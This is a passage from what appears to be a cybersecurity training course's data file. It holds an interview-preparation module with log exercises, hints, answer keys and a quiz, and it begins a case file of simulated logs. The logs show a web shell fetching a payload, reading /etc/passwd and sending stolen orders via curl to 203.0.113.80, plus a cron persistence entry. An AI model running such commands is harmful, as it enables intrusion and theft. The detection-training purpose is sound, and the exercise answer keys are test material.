can one follow your thoughts, do you say what you do not know, and do you know the limit? The third question is made so that you cannot know the answer.",answer:{steps:["&quot;I first asked what is normal ...&quot;, &quot;It looks like a guessed password ...&quot;, &quot;I do not know it.","I know that Kerberos ...&quot;, &quot;I would not touch it without a written permission&quot;."]},titleHtml:"Now the team: Alison and Peter"},{id:"from",title:"The practical task. In `~/test/auth.log`: from which address did somebody get in who should not have?",type:"answer_submitted",prompt:"IP address",accept:["198.51.100.140"],see:{t:"The practical task",id:"s-the-practical-task"},near:[{k:"ans",v:"203.0.113.9",html:"He tried a lot, but he never got in. Look for Accepted."},{k:"ans",v:"10.8.0.34",html:"This is Peter. He mistyped his password once and then used his key."},{k:"prog",name:"grep"}],hints:["<code>grep Accepted ~/test/auth.log</code> shows all who got in.","Alison and Peter sign in with a key, from 10.8.0.x. One line is different.","<code>Accepted password</code> comes from <strong>198.51.100.140</strong>."],learnHtml:"Alison turns the screen round: a log from a mail server, fifteen minutes. Do not read all the lines. First ask who got in at all, then compare: what is normal on this server, and what is different?",answer:{v:"198.51.100.140"},titleHtml:"The practical task. In <code>~/test/auth.log</code>: from which address did somebody get in who should not have?"},{id:"acc",title:"With which account?",type:"answer_submitted",prompt:"User name",accept:["backup"],see:{t:"The practical task",id:"s-the-practical-task"},near:[{k:"prog",name:"grep"}],hints:["Look at the word after <code>for</code>.","<code>grep &#39;Accepted password&#39; ~/test/auth.log</code>","The account is called <strong>backup</strong>."],learnHtml:"In the same line stands the account. Think about it for a moment: this is no person. An account of a program, with a password that can be guessed, and that works from the internet. Three mistakes in one line.",answer:{v:"backup"},titleHtml:"With which account?"},{id:"tries",title:"How many times had he failed with this account before?",type:"answer_submitted",prompt:"Number",accept:["23"],see:{t:"The practical task",id:"s-the-practical-task"},near:[{k:"ans",v:"62",html:"These are all failures of all addresses. Only the ones for backup."},{k:"ans",v:"38",html:"These are the tries of the other address, for accounts that do not exist."},{k:"prog",name:"grep"}],hints:["<code>grep -c</code> counts the lines that fit.","<code>grep -c &#39;Failed password for backup&#39; ~/test/auth.log</code>","He failed <strong>23</strong> times."],learnHtml:"&quot;How often did he try it before?&quot; asks Peter. The number belongs in the note, because it shows that somebody guessed, and that it was not a colleague who mistyped his password. Count only this account and this address.",answer:{v:"23"},titleHtml:"How many times had he failed with this account before?"},{id:"note",title:"Write your answer into `~/test/answer.txt`: address, account, the time of the success, and what should happen next",detail:"For example, a sentence that begins with *Next:*",type:"simulated_state",condition:"has(/home/learner/test/answer.txt, /198\\.51\\.100\\.140/) && has(/home/learner/test/answer.txt, /backup/) && has(/home/learner/test/answer.txt, /0?3:41/) && has(/home/learner/test/answer.txt, /next/i)",see:{t:"The practical task",id:"s-the-practical-task"},near:[{k:"if",cond:"exists(/home/learner/test/answer.txt) && !has(/home/learner/test/answer.txt, /next/i)",html:"What shall the next shift do? Add a sentence that begins with Next."},{k:"if",cond:"exists(/home/learner/test/answer.txt) && !has(/home/learner/test/answer.txt, /3:41/)",html:"When did he get in? Take the time from the line with Accepted."},{k:"prog",name:"echo"},{k:"prog",name:"nano"}],hints:["The time of the success stands in the line with <code>Accepted password</code>.","Write the file with <code>echo &#39;...&#39; &gt; ~/test/answer.txt</code>, or with an editor.","<code>echo &#39;198.51.100.140 guessed the password of the account backup: 23 failures, success on 17 Nov at 03:41. Next: lock the account, block the address, check what happened after 03:41, inform the response team.&#39; &gt; ~/test/answer.txt</code>"],learnHtml:"Finding it is half of the task. The other half is a note that somebody can use at six in the morning without calling you. From where, which account, when, and what must happen next. Two sentences are enough.",answer:{cmds:["echo '198.51.100.140 guessed the password of the account backup: 23 failures, success on 17 Nov at 03:41. Next: lock the account, block the address, check what happened after 03:41, inform the response team.' > ~/test/answer.txt"]},titleHtml:"Write your answer into <code>~/test/answer.txt</code>: address, account, the time of the success, and what should happen next",detailHtml:"For example, a sentence that begins with <em>Next:</em>"},{id:"ask",title:'"What would you like to know?" Sort your questions on the second board',type:"simulated_state",condition:"lane.ask == ok",see:{t:"Your questions",id:"s-your-questions"},near:[{k:"if",cond:"lane.ask.n >= 7",html:"Nearly. Look at the red cards."}],hints:["Second tab of the Sorting Board.","What stands on the website, you do not ask. And one of the questions shows that he has done something without permission.","Ask it now: shift, teacher, bad day, half a year. Later: weekend work, holiday. Not like this: what the company does, boss, firewall."],learnHtml:"&quot;What would you like to know?&quot; Now you ask. Whoever says &quot;nothing, thank you&quot; gives away the best part. Nine questions lie on the board. Some tell you how the work really is, some have a better moment, and three of them hurt you.",answer:{steps:["Ask it now: shift, teacher, bad day, half a year.","Later: weekend work, holiday.","Not like this: what the company does, boss, firewall."]},titleHtml:"&quot;What would you like to know?&quot; Sort your questions on the second board"},{id:"end",title:"The last five minutes: third tab of **Talk**",type:"simulated_state",condition:"talk.end == done && talk.end.result == clean",see:{t:"Your questions",id:"s-your-questions"},near:[{k:"if",cond:"talk.end.result == weak || talk.end.result == fine",html:"There was a weak answer. Press <code>Start again</code> and take the calm way both times."}],hints:["Friendly, clear, and back to the work.","An offer is something that one reads. Say until when you will answer.","&quot;I would like to stay with the job ...&quot;, then &quot;I would be very happy. When I have it in writing ...&quot;"],learnHtml:"Everybody is tired, and now two questions come that have thrown many people off course. One of them should not be asked at all. The other one is meant kindly, and still you should not say yes at once.",answer:{steps:["&quot;I would like to stay with the job ...&quot;, then &quot;I would be very happy.","When I have it in writing ...&quot;"]},titleHtml:"The last five minutes: third tab of <strong>Talk</strong>"},{id:"after",title:"Two weeks later, there is an answer in the **Mailbox**. React to it",type:"simulated_state",condition:"mail.result.reply == feedback",see:{t:"Afterwards",id:"s-afterwards"},near:[{k:"if",cond:"mail.result.reply == angry",html:"Now the door is closed. Choose again."},{k:"if",cond:"mail.result.reply == silent",html:"Nothing happens, and that is a pity. Choose again."}],hints:["Read the mail to the end. What did they like, and what comes in spring?","Ask for one single thing that you can improve.","<code>Thank you, and one question</code>"],learnHtml:"Two weeks later there is a mail. It is not the one that Owen had hoped for. Now it shows who wants to work in this field for a long time. There are three ways to react. One of them opens a door.",answer:{steps:["<code>Thank you, and one question</code>"]},titleHtml:"Two weeks later, there is an answer in the <strong>Mailbox</strong>. React to it"}],flags:[],quiz:[{id:"q1",prompt:"You are asked something that you do not know. What do you say?",options:["That you do not know it, and how you would find out","Nothing, and you wait for the next question, which will be easier","Something that sounds good, with a firm voice","That this question was not in the advertisement"],correct:0,explanation:"In a shift, somebody who invents an answer is dangerous. Somebody who says it and looks it up is worth a lot.",promptHtml:"You are asked something that you do not know. What do you say?",optionsHtml:["That you do not know it, and how you would find out","Nothing, and you wait for the next question, which will be easier","Something that sounds good, with a firm voice","That this question was not in the advertisement"],explHtml:"In a shift, somebody who invents an answer is dangerous. Somebody who says it and looks it up is worth a lot."},{id:"q2",prompt:"What does STAR stand for?",options:["Start, talk, answer, relax","Situation, task, action, result","Security, testing, analysis, report","Strong, tidy, active, reliable"],correct:1,explanation:"With these four parts, a story stays short, and the listener learns what you did yourself.",promptHtml:"What does STAR stand for?",optionsHtml:["Start, talk, answer, relax","Situation, task, action, result","Security, testing, analysis, report","Strong, tidy, active, reliable"],explHtml:"With these four parts, a story stays short, and the listener learns what you did yourself."},{id:"q3",prompt:"In a practical task you get stuck. What is the best thing to do?",options:["Ask for the solution, because the time is limited and the others want to go to lunch","Say nothing until you have the solution","Say aloud what you have tried and what you would try next","Give up at once, so that nobody loses time"],correct:2,explanation:"They want to see how you think. Silence shows nothing, and a wrong way that is explained shows a lot.",promptHtml:"In a practical task you get stuck. What is the best thing to do?",optionsHtml:["Ask for the solution, because the time is limited and the others want to go to lunch","Say nothing until you have the solution","Say aloud what you have tried and what you would try next","Give up at once, so that nobody loses time"],explHtml:"They want to see how you think. Silence shows nothing, and a wrong way that is explained shows a lot."},{id:"q4",prompt:"Which question to the company tells you the most?",options:["What does your company do?","What was your last bad day, and what did you change after it?","How large is the car park?","When can I become the head of the department?"],correct:1,explanation:"If they tell it openly and without looking for somebody to blame, it is probably a good place to learn.",promptHtml:"Which question to the company tells you the most?",optionsHtml:["What does your company do?","What was your last bad day, and what did you change after it?","How large is the car park?","When can I become the head of the department?"],explHtml:"If they tell it openly and without looking for somebody to blame, it is probably a good place to learn."},{id:"q5",prompt:"You get a refusal. What helps you most?",options:["A friendly question for one thing that you can improve","A long letter that explains why the decision was wrong","Writing about the company on the internet","Not applying anywhere for half a year"],correct:0,explanation:"Often another person fitted by a little more. Whoever reacts well is remembered, and sometimes called later.",promptHtml:"You get a refusal. What helps you most?",optionsHtml:["A friendly question for one thing that you can improve","A long letter that explains why the decision was wrong","Writing about the company on the internet","Not applying anywhere for half a year"],explHtml:"Often another person fitted by a little more. Whoever reacts well is remembered, and sometimes called later."}],groups:[{title:"The evening before",checks:["read","news","star"]},{title:"Eleven o'clock",checks:["hr","tech"]},{title:"The task on the computer",checks:["from","acc","tries","note"]},{title:"Until the end, and after it",checks:["ask","end","after"]}],walk:`<ol>
<li>90 minutes.</li>
<li><code>cat ~/northgate/news.txt</code>: false invoices.</li>
<li>Board: September and holiday, nobody else, called and wrote down, found within an hour and a list. Leave out accounting and &quot;sorry&quot;.</li>
<li>Judith: short and with a reason, the newspaper, towards something, network traffic.</li>
<li>Alison and Peter: steps, a guess with a reason, &quot;I do not know it&quot; with a way, permission.</li>
<li><code>grep &#39;Accepted password&#39; ~/test/auth.log</code>: 198.51.100.140.</li>
<li>The account is backup.</li>
<li><code>grep -c &#39;Failed password for backup from 198.51.100.140&#39; ~/test/auth.log</code>: 23.</li>
<li>The note as above, in <code>~/test/answer.txt</code>.</li>
<li>Ask now: shift, teacher, bad day, half a year. Later: weekend work, holiday. Not like this: the other three.</li>
<li>Friendly back to the work, and time to read the contract.</li>
<li>&quot;Thank you, and one question&quot;.</li>
</ol>
`,lessonHtml:`<h2 id="s-what-you-ll-learn">What you&#39;ll learn</h2>
<ul>
<li>To prepare an interview in one evening</li>
<li>To tell your story in four parts</li>
<li>What to say when you do not know the answer</li>
<li>To solve a practical task so that others can follow you</li>
<li>To ask questions back, and to deal with a refusal</li>
</ul>
<h2 id="s-what-they-want-to-find-out">What they want to find out</h2>
<p>Nobody expects a beginner to know everything. In an interview, the other side wants to answer three questions:</p>
<ol>
<li><strong>Can this person do it, or learn it?</strong> That is why there are tasks and technical questions.</li>
<li><strong>Will this person tell us when something goes wrong?</strong> In security, this is worth more than knowledge.</li>
<li><strong>Do we want to spend an early shift with this person?</strong></li>
</ol>
<p>And you want to find out something as well: is this a place where you can learn?</p>
<h2 id="s-one-evening-of-preparation">One evening of preparation</h2>
<ul>
<li><strong>The invitation.</strong> Who will be there, how long, is there a task? If you need something so that you can take part well, such as a quiet room, more time or a step-free entrance, say so. That is normal.</li>
<li><strong>The company.</strong> Read its website and the news. You need two things: what does it live from, and what has happened lately?</li>
<li><strong>The advertisement.</strong> Take every condition, and think of one example from your work for it.</li>
<li><strong>Three stories.</strong> A difficult situation, a mistake, something you are proud of.</li>
<li><strong>Your own work.</strong> Look at your portfolio again. They will ask about it.</li>
</ul>
<p>If the interview is by video, try the sound and the picture the day before.</p>
<h2 id="s-a-story-in-four-parts">A story in four parts</h2>
<p>&quot;Tell us about a time when ...&quot; For such questions there is a simple form, <strong>STAR</strong>:</p>
<div class="md-t"><table>
<thead>
<tr>
<th>Part</th>
<th>Question</th>
<th>How long</th>
</tr>
</thead>
<tbody><tr>
<td><strong>Situation</strong></td>
<td>Where and when?</td>
<td>Two sentences</td>
</tr>
<tr>
<td><strong>Task</strong></td>
<td>What was up to you?</td>
<td>One sentence</td>
</tr>
<tr>
<td><strong>Action</strong></td>
<td>What did <em>you</em> do?</td>
<td>The longest part</td>
</tr>
<tr>
<td><strong>Result</strong></td>
<td>What came out, and what did you learn?</td>
<td>Two sentences</td>
</tr>
</tbody></table></div>
<p>Say <em>I</em> where it was you, and <em>we</em> where it was the team. Leave out bad words about others and excuses.</p>
<h2 id="s-when-you-do-not-know-it">When you do not know it</h2>
<p>It will happen. There is a good answer in three parts:</p>
<blockquote>
<p>&quot;I do not know that. I know that ... <em>(what is near it)</em>. I would look it up in ... and then try ...&quot;</p>
</blockquote>
<p>Never invent something. The person who asks knows the answer. One invented answer makes him doubt the ten right ones.</p>
<p>And there is one question that sounds harmless: <em>&quot;Could you get into ...?&quot;</em> The right answer always contains the word <strong>permission</strong>.</p>
<h2 id="s-the-practical-task">The practical task</h2>
<p>Often you get a log, a small network or a piece of code. They look at your way, not only at the result.</p>
<ol>
<li>Read the task to the end.</li>
<li>Say what you will do, then do it.</li>
<li>First count, then look at single lines.</li>
<li>If you get stuck, say what you have tried.</li>
<li>Write the result so that the next shift can use it.</li>
</ol>
<p>For a log of sign-ins with SSH, these lines help:</p>
<pre><code>grep -c &#39;Failed password&#39; ~/test/auth.log                       how many failures?
grep &#39;Accepted&#39; ~/test/auth.log                                 who got in?
grep &#39;Failed password&#39; ~/test/auth.log | grep -oE &#39;from [0-9.]+&#39; | sort | uniq -c
</code></pre>
<p><code>Accepted publickey</code> means: signed in with a key. <code>Accepted password</code> means: with a password. Look at what is normal on this server, then at what is different.</p>
<p>A good note has four parts: from where, which account, when, and <strong>what happens next</strong>.</p>
<blockquote>
<p>198.51.100.140 guessed the password of the account backup (23 failures, then success on 17 Nov at 03:41). Next: lock the account, block the address, check what happened after 03:41, inform the response team.</p>
</blockquote>
<h2 id="s-your-questions">Your questions</h2>
<p>&quot;What would you like to know?&quot; is not politeness. It is part of the interview. Good questions:</p>
<ul>
<li>What does a normal shift look like?</li>
<li>Who will teach me in the first three months?</li>
<li>What was the last bad day, and what did you change after it?</li>
<li>How will you know after half a year that I was the right person?</li>
</ul>
<p>Do not ask what stands on the first page of their website. Money, holidays and contract are important. Their best place is when there is an offer. If they ask you earlier, answer calmly.</p>
<p><strong>Questions that they should not ask:</strong> family plans, religion, illness, age. In many countries, a decision based on them is forbidden. You need not answer. Lead back to the work in a friendly way.</p>
<h2 id="s-afterwards">Afterwards</h2>
<ul>
<li>Write down which questions were asked. This is the best preparation for the next interview.</li>
<li>An offer: ask for it in writing, read it, and answer by the agreed day.</li>
<li>A refusal: it happens to everybody, and more often than people tell you. Say thank you, and ask for <em>one</em> thing that you can improve.</li>
</ul>
<p>Practise aloud, with a friend or in front of a wall. In your head, every answer is good.</p>
<h2 id="s-further-reading">Further reading</h2>
<ul>
<li><a href="https://nationalcareers.service.gov.uk/careers-advice/interview-advice" target="_blank" rel="noopener noreferrer">National Careers Service (UK): interview advice</a></li>
<li><a href="https://nationalcareers.service.gov.uk/careers-advice/interview-advice/the-star-method" target="_blank" rel="noopener noreferrer">National Careers Service (UK): the STAR method</a></li>
</ul>
`,module:"24-frameworks"},{schema_version:1,id:"15-case-file",title:"Case file: the trial week",summary:"A trial week in the early shift of Northgate Foods, and on the third day a supplier calls for help. Read the traces, map them, find the gaps in your own alarms, write a rule, connect the case with another one, and hand over a report. Everything from this module, in one morning.",track:"core",difficulty:"advanced",estimated_minutes:80,tags:["case","mitre att&ck","web shell","coverage","detection","pivoting","report","capstone"],objectives:["Rebuild an attack on a web server from logs","Map ten events and make a layer","Compare the layer with the alarms of a company","Write and test a rule for web shells","Turn a case into recommendations with CSF and CIS","Hand over a report that others can use"],standards:{mitre_attack:["T1595.003","T1190","T1505.003","T1087.001","T1105","T1053.003","T1552.001","T1021.004","T1560.001","T1041"],nist:["CSWP 29","SP 800-61r3"],cis:["Control 7","Control 13","Control 16"]},lesson:"lesson.md",desktop:{machine:"linux",kits:["risk","frames"],apps:["mailbox","terminal","mapper","chart","bench","atlas","dossier","report","guide"],open:["mailbox"],banner:!1,notify:{title:"Alison: your first case",body:"Good morning! Larkfield Cold Stores has sent us their logs. They supply half of our shops. Take it, I am at the next desk. You will not find the solution in one place, but you know all the tools.",icon:"mailbox"},files:[{path:"/home/learner/case/README",age:0,content:`From Larkfield Cold Stores

web.log         requests to the web shop, 14 to 16 November (server web, 10.40.1.5)
process.csv     programs that were started on the servers web and files
crontab.txt     planned jobs of the user www-data, found this morning
config.php      from the web server, /var/www/shop

The shop runs as the user www-data. It makes small versions of pictures with /usr/bin/convert.
files is 10.40.1.9, with the orders of all customers.
`},{path:"/home/learner/case/web.log",age:0,content:`198.51.100.23 - - [14/Nov/2026:06:57:42 +0000] "GET /img/logo.png HTTP/1.1" 200 13428
198.51.100.12 - - [14/Nov/2026:07:28:57 +0000] "GET /order HTTP/1.1" 200 5889
198.51.100.12 - - [14/Nov/2026:07:30:53 +0000] "GET /img/logo.png HTTP/1.1" 200 15848
198.51.100.23 - - [14/Nov/2026:08:29:36 +0000] "GET /contact HTTP/1.1" 200 19365
198.51.100.12 - - [14/Nov/2026:08:31:53 +0000] "GET /prices HTTP/1.1" 200 5297
198.51.100.12 - - [14/Nov/2026:08:39:00 +0000] "GET /order HTTP/1.1" 200 21950
198.51.100.23 - - [14/Nov/2026:08:48:58 +0000] "GET /contact HTTP/1.1" 200 5357
198.51.100.31 - - [14/Nov/2026:09:43:31 +0000] "GET /contact HTTP/1.1" 200 1204
198.51.100.57 - - [14/Nov/2026:11:39:50 +0000] "GET /css/shop.css HTTP/1.1" 200 1269
198.51.100.57 - - [14/Nov/2026:12:00:33 +0000] "GET / HTTP/1.1" 200 5877
198.51.100.57 - - [14/Nov/2026:13:01:03 +0000] "GET /prices HTTP/1.1" 200 12735
198.51.100.31 - - [14/Nov/2026:13:07:21 +0000] "GET /css/shop.css HTTP/1.1" 200 12356
198.51.100.44 - - [14/Nov/2026:13:49:48 +0000] "GET /contact HTTP/1.1" 200 9076
198.51.100.23 - - [14/Nov/2026:14:25:16 +0000] "GET /prices HTTP/1.1" 200 7462
198.51.100.12 - - [14/Nov/2026:14:59:47 +0000] "GET /order HTTP/1.1" 200 2804
198.51.100.44 - - [14/Nov/2026:15:25:59 +0000] "GET /prices HTTP/1.1" 200 6572
198.51.100.18 - - [14/Nov/2026:15:33:31 +0000] "GET / HTTP/1.1" 200 4508
198.51.100.31 - - [14/Nov/2026:16:24:57 +0000] "GET /order HTTP/1.1" 200 15168
198.51.100.57 - - [14/Nov/2026:16:59:44 +0000] "GET /contact HTTP/1.1" 200 13974
198.51.100.23 - - [14/Nov/2026:17:05:15 +0000] "GET /order HTTP/1.1" 200 6091
198.51.100.18 - - [14/Nov/2026:17:51:20 +0000] "GET /order HTTP/1.1" 200 17456
198.51.100.31 - - [14/Nov/2026:18:03:04 +0000] "GET /css/shop.css HTTP/1.1" 200 18885
198.51.100.12 - - [14/Nov/2026:18:27:22 +0000] "GET /img/logo.png HTTP/1.1" 200 10606
198.51.100.31 - - [14/Nov/2026:19:14:36 +0000] "GET /contact HTTP/1.1" 200 16743
198.51.100.12 - - [14/Nov/2026:20:19:35 +0000] "GET /contact HTTP/1.1" 200 13319
198.51.100.31 - - [14/Nov/2026:21:36:30 +0000] "GET / HTTP/1.1" 200 17094
192.0.2.201 - - [14/Nov/2026:22:05:02 +0000] "GET /admin HTTP/1.1" 404 162
192.0.2.201 - - [14/Nov/2026:22:05:03 +0000] "GET /backup.zip HTTP/1.1" 404 162
192.0.2.201 - - [14/Nov/2026:22:05:07 +0000] "GET /wp-login.php HTTP/1.1" 404 162
192.0.2.201 - - [14/Nov/2026:22:05:08 +0000] "GET /phpmyadmin/ HTTP/1.1" 404 162
192.0.2.201 - - [14/Nov/2026:22:05:10 +0000] "GET /.git/config HTTP/1.1" 404 162
192.0.2.201 - - [14/Nov/2026:22:05:11 +0000] "GET /.env HTTP/1.1" 404 162
192.0.2.201 - - [14/Nov/2026:22:05:15 +0000] "GET /old/ HTTP/1.1" 404 162
192.0.2.201 - - [14/Nov/2026:22:05:19 +0000] "GET /test.php HTTP/1.1" 404 162
192.0.2.201 - - [14/Nov/2026:22:05:21 +0000] "GET /upload.php HTTP/1.1" 200 1840
192.0.2.201 - - [14/Nov/2026:22:05:23 +0000] "GET /uploads/ HTTP/1.1" 403 162
192.0.2.201 - - [14/Nov/2026:22:05:25 +0000] "GET /config.php.bak HTTP/1.1" 404 162
192.0.2.201 - - [14/Nov/2026:22:05:29 +0000] "GET /shell.php HTTP/1.1" 404 162
192.0.2.201 - - [14/Nov/2026:22:05:31 +0000] "GET /cgi-bin/test HTTP/1.1" 404 162
192.0.2.201 - - [14/Nov/2026:22:05:33 +0000] "GET /server-status HTTP/1.1" 403 162
192.0.2.201 - - [15/Nov/2026:01:12:20 +0000] "POST /upload.php HTTP/1.1" 200 88
192.0.2.201 - - [15/Nov/2026:01:12:41 +0000] "GET /img/logo2.php?c=id HTTP/1.1" 200 1419
192.0.2.201 - - [15/Nov/2026:01:13:05 +0000] "GET /img/logo2.php?c=uname+-a HTTP/1.1" 200 2089
192.0.2.201 - - [15/Nov/2026:01:13:30 +0000] "GET /img/logo2.php?c=cat+/etc/passwd HTTP/1.1" 200 255
192.0.2.201 - - [15/Nov/2026:01:15:12 +0000] "GET /img/logo2.php?c=curl+-o+/tmp/.s+http://203.0.113.80/s HTTP/1.1" 200 554
192.0.2.201 - - [15/Nov/2026:01:16:02 +0000] "GET /img/logo2.php?c=crontab+/tmp/c HTTP/1.1" 200 2297
192.0.2.201 - - [15/Nov/2026:01:21:48 +0000] "GET /img/logo2.php?c=cat+/var/www/shop/config.php HTTP/1.1" 200 811
198.51.100.18 - - [15/Nov/2026:06:06:50 +0000] "GET /css/shop.css HTTP/1.1" 200 15836
198.51.100.18 - - [15/Nov/2026:06:09:16 +0000] "GET /contact HTTP/1.1" 200 17496
198.51.100.18 - - [15/Nov/2026:06:17:21 +0000] "GET /order HTTP/1.1" 200 12402
198.51.100.18 - - [15/Nov/2026:07:23:26 +0000] "GET /contact HTTP/1.1" 200 6275
198.51.100.23 - - [15/Nov/2026:09:04:41 +0000] "GET /prices HTTP/1.1" 200 3018
198.51.100.23 - - [15/Nov/2026:09:10:42 +0000] "GET /contact HTTP/1.1" 200 16412
198.51.100.31 - - [15/Nov/2026:09:33:46 +0000] "GET /img/logo.png HTTP/1.1" 200 5826
198.51.100.44 - - [15/Nov/2026:09:53:46 +0000] "GET /contact HTTP/1.1" 200 11671
198.51.100.23 - - [15/Nov/2026:10:21:06 +0000] "GET /order HTTP/1.1" 200 15720
198.51.100.44 - - [15/Nov/2026:11:02:42 +0000] "GET / HTTP/1.1" 200 20753
198.51.100.57 - - [15/Nov/2026:11:03:29 +0000] "GET /img/logo.png HTTP/1.1" 200 7668
198.51.100.31 - - [15/Nov/2026:11:27:04 +0000] "GET /order HTTP/1.1" 200 15177
198.51.100.44 - - [15/Nov/2026:11:41:12 +0000] "GET /img/logo.png HTTP/1.1" 200 18723
198.51.100.12 - - [15/Nov/2026:13:21:59 +0000] "GET /prices HTTP/1.1" 200 21717
198.51.100.31 - - [15/Nov/2026:13:42:01 +0000] "GET /order HTTP/1.1" 200 13961
198.51.100.31 - - [15/Nov/2026:14:24:29 +0000] "GET /contact HTTP/1.1" 200 21518
198.51.100.18 - - [15/Nov/2026:16:20:58 +0000] "GET /css/shop.css HTTP/1.1" 200 19931
198.51.100.18 - - [15/Nov/2026:16:23:25 +0000] "GET /img/logo.png HTTP/1.1" 200 21885
198.51.100.44 - - [15/Nov/2026:16:29:55 +0000] "GET /img/logo.png HTTP/1.1" 200 14063
198.51.100.12 - - [15/Nov/2026:16:31:20 +0000] "GET /img/logo.png HTTP/1.1" 200 12344
198.51.100.31 - - [15/Nov/2026:16:45:36 +0000] "GET /img/logo.png HTTP/1.1" 200 3475
198.51.100.18 - - [15/Nov/2026:17:48:36 +0000] "GET /img/logo.png HTTP/1.1" 200 6379
198.51.100.23 - - [15/Nov/2026:20:28:01 +0000] "GET /contact HTTP/1.1" 200 15900
198.51.100.18 - - [15/Nov/2026:20:34:10 +0000] "GET /order HTTP/1.1" 200 5846
198.51.100.31 - - [15/Nov/2026:21:30:58 +0000] "GET /contact HTTP/1.1" 200 20240
198.51.100.12 - - [15/Nov/2026:21:36:58 +0000] "GET /contact HTTP/1.1" 200 19741
198.51.100.31 - - [16/Nov/2026:06:58:54 +0000] "GET /css/shop.css HTTP/1.1" 200 19372
198.51.100.23 - - [16/Nov/2026:07:14:02 +0000] "GET /contact HTTP/1.1" 200 11504
198.51.100.57 - - [16/Nov/2026:07:40:24 +0000] "GET /img/logo.png HTTP/1.1" 200 18255
198.51.100.23 - - [16/Nov/2026:08:08:03 +0000] "GET /img/logo.png HTTP/1.1" 200 9251
198.51.100.44 - - [16/Nov/2026:08:11:44 +0000] "GET /css/shop.css HTTP/1.1" 200 10735
198.51.100.18 - - [16/Nov/2026:09:41:15 +0000] "GET /contact HTTP/1.1" 200 14737
198.51.100.31 - - [16/Nov/2026:11:53:15 +0000] "GET /order HTTP/1.1" 200 5970
198.51.100.18 - - [16/Nov/2026:12:54:14 +0000] "GET /img/logo.png HTTP/1.1" 200 17278
198.51.100.44 - - [16/Nov/2026:12:59:35 +0000] "GET /img/logo.png HTTP/1.1" 200 21496
198.51.100.31 - - [16/Nov/2026:13:20:51 +0000] "GET /order HTTP/1.1" 200 11926
198.51.100.12 - - [16/Nov/2026:13:26:44 +0000] "GET /css/shop.css HTTP/1.1" 200 6194
198.51.100.31 - - [16/Nov/2026:13:39:18 +0000] "GET /css/shop.css HTTP/1.1" 200 21846
198.51.100.23 - - [16/Nov/2026:14:10:36 +0000] "GET /order HTTP/1.1" 200 5676
198.51.100.31 - - [16/Nov/2026:14:13:15 +0000] "GET /order HTTP/1.1" 200 16882
198.51.100.12 - - [16/Nov/2026:14:57:26 +0000] "GET /order HTTP/1.1" 200 7891
198.51.100.44 - - [16/Nov/2026:15:37:40 +0000] "GET /order HTTP/1.1" 200 11262
198.51.100.44 - - [16/Nov/2026:16:39:07 +0000] "GET / HTTP/1.1" 200 9265
198.51.100.31 - - [16/Nov/2026:16:57:55 +0000] "GET /order HTTP/1.1" 200 6464
198.51.100.44 - - [16/Nov/2026:17:26:41 +0000] "GET /css/shop.css HTTP/1.1" 200 13191
198.51.100.23 - - [16/Nov/2026:18:21:42 +0000] "GET / HTTP/1.1" 200 5016
198.51.100.57 - - [16/Nov/2026:18:42:06 +0000] "GET /contact HTTP/1.1" 200 11561
198.51.100.12 - - [16/Nov/2026:19:08:07 +0000] "GET /img/logo.png HTTP/1.1" 200 3619
198.51.100.18 - - [16/Nov/2026:19:22:09 +0000] "GET /img/logo.png HTTP/1.1" 200 11965
198.51.100.18 - - [16/Nov/2026:20:42:32 +0000] "GET /prices HTTP/1.1" 200 16479
198.51.100.57 - - [16/Nov/2026:21:14:43 +0000] "GET /prices HTTP/1.1" 200 19391
198.51.100.57 - - [16/Nov/2026:21:41:40 +0000] "GET /contact HTTP/1.1" 200 16112
`},{path:"/home/learner/case/process.csv",age:0,content:`time,computer,user,parent,command
2026-11-15 01:12:41,web,www-data,php-fpm,sh -c id
2026-11-15 01:13:05,web,www-data,php-fpm,sh -c uname -a
2026-11-15 01:13:30,web,www-data,php-fpm,sh -c cat /etc/passwd
2026-11-15 01:15:12,web,www-data,php-fpm,sh -c curl -o /tmp/.s http://203.0.113.80/s
2026-11-15 03:00:00,web,root,cron,sh -c /usr/local/bin/backup.sh
2026-11-15 06:14:09,web,www-data,php-fpm,sh -c /usr/bin/convert ham.jpg -resize 400 small/ham.jpg
2026-11-15 07:40:31,web,root,sshd,-bash
2026-11-15 09:22:51,web,www-data,php-fpm,sh -c /usr/bin/convert box.jpg -resize 400 small/box.jpg
2026-11-15 10:05:17,web,root,bash,systemctl status nginx
2026-11-15 11:48:02,web,www-data,php-fpm,/usr/sbin/sendmail -t
2026-11-15 14:31:40,web,www-data,php-fpm,sh -c /usr/bin/convert crate.jpg -resize 400 small/crate.jpg
2026-11-15 18:00:00,web,root,cron,sh -c /usr/local/bin/clean.sh
2026-11-16 02:10:20,web,www-data,.s,ssh stock@10.40.1.9
2026-11-16 02:18:44,files,stock,bash,tar czf /tmp/o.tgz /srv/orders
2026-11-16 02:21:09,files,stock,bash,curl -T /tmp/o.tgz http://203.0.113.80/up
`},{path:"/home/learner/case/crontab.txt",age:0,content:`# m h  dom mon dow   command
*/10 * * * * /tmp/.s
`},{path:"/home/learner/case/config.php",age:0,content:`<?php
// shop settings
$files_host = '10.40.1.9';
$files_user = 'stock';
$files_password = 'Frozen-Peas-7';
`},{path:"/home/learner/association/calder.txt",age:20,content:`Calder Marine, 28 October 2026
infrastructure  203.0.113.50, cdn.tide-update.example
capability      kit.exe, document with a macro
`},{path:"/home/learner/association/moorfield.txt",age:14,content:`Moorfield Crane Hire, 4 November 2026
infrastructure  203.0.113.80
capability      a small file in the picture folder of the website, a job every ten minutes
result          the price list was stolen. Nobody noticed it for eight days
`},{path:"/home/learner/association/tidewell.txt",age:40,content:`Tidewell Boats, 6 October 2026
infrastructure  192.0.2.77
capability      curl, 7-Zip
`}],frames:{resume:{map1:{map:["scan","hole","shell"]},map2:{map:["users","tool","cron","pass"]},map3:{map:["ssh","pack","out"]},layer:{mapLayer:!0,open:["~/layers/larkfield.json","~/layers/northgate.json"]},gaps:{layer:{name:"gaps",techniques:[["T1595.003",1],["T1190",1],["T1505.003",1],["T1087.001",1],["T1105",1],["T1552.001",1],["T1041",1],["T1053.003",0],["T1021.004",0],["T1560.001",0]]}},report:{set:{"report.ok":!0}}},map:{title:"Larkfield",lead:"Ten traces. Find each one in the logs, understand it, and write down its number.",file:"~/case/mapping.csv",layer:{path:"~/layers/larkfield.json",name:"larkfield"},rows:[{id:"scan",time:"14 Nov 22:05",what:"In half a minute, somebody asks for 14 pages that he has on a list: /admin, /backup.zip, /.env ...",src:"web.log",want:["T1595.003","T1595.002"],yes:"He looks for forgotten doors, before he attacks.",no:{T1046:"That would be ports in a network. Here he asks a website for pages. And he is still outside: look under Reconnaissance."}},{id:"hole",time:"15 Nov 